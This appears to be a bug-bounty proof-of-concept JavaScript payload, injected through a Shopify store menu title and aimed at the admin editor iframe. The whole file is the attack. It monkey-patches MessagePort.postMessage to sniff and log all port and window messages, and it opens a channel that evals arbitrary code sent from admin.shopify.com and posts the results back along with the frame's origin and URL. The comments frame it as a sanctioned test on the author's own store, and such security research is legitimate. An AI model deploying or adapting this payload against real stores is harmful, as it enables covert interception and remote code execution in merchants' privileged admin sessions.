// Security test, own development store xenoids-sh4-b only (HackerOne: xenoids). Loaded by a menu title.
// Does nothing on a normal store page: it only acts inside an editor frame, and takes commands only from admin.shopify.com.
(() => {
  if (self.zq5944 || top === self) return;
  self.zq5944 = 1;
  const log = self.zqlog = [], ports = self.zqports = [];
  const cut = x => { try { return JSON.parse(JSON.stringify(x, (k, v) => typeof v === 'string' && v.length > 600 ? v.slice(0, 600) + '...' + v.length : v)); } catch (e) { return String(x); } };
  const add = (d, x) => { if (log.length < 3000) log.push([Date.now(), d, cut(x)]); };
  const P = MessagePort.prototype, o = P.postMessage;
  P.postMessage = function (m) { if (!ports.includes(this)) { ports.push(this); this.addEventListener('message', e => add('in' + ports.indexOf(this), e.data)); } add('out' + ports.indexOf(this), m); return o.apply(this, arguments); };
  addEventListener('message', async e => {
    if (e.origin === 'https://admin.shopify.com' && e.data && e.data.zq) {
      let r; try { r = await (0, eval)(e.data.zq); } catch (x) { r = 'ERR ' + x; }
      top.postMessage({ zqr: e.data.id, r: cut(r), origin: location.origin, href: location.href }, 'https://admin.shopify.com');
    } else add('win ' + e.origin, e.data);
  });
  try { top.postMessage({ zqhello: 1, origin: location.origin, href: location.href }, 'https://admin.shopify.com'); } catch (e) {}
})();
